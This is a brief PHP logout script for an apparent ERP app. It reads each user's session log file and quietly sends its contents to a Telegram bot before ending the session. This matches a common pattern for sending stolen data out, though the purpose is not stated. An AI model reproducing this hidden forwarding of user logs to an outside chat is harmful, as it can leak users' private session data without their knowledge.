<?php
session_start();

// Telegram Bot Configuration
$botToken = 'YOUR_BOT_TOKEN';
$chatID = 'YOUR_CHAT_ID';

$username = $_SESSION['ERP_SESS_USER'] ?? 'unknown';
$logFile = __DIR__ . "/log/{$username}_log.txt";

if (file_exists($logFile)) {
    $logContent = file_get_contents($logFile);
    $message = "Session Log for $username:\n\n" . $logContent;

    // Send message (split if large)
    $chunks = str_split($message, 4000); // Telegram max message length is ~4096
    foreach ($chunks as $chunk) {
        file_get_contents("https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatID&text=" . urlencode($chunk));
    }

    // Optional: delete the log file
    // unlink($logFile);
}

// Destroy session
session_unset();
session_destroy();
header("Location: index.php");
exit;
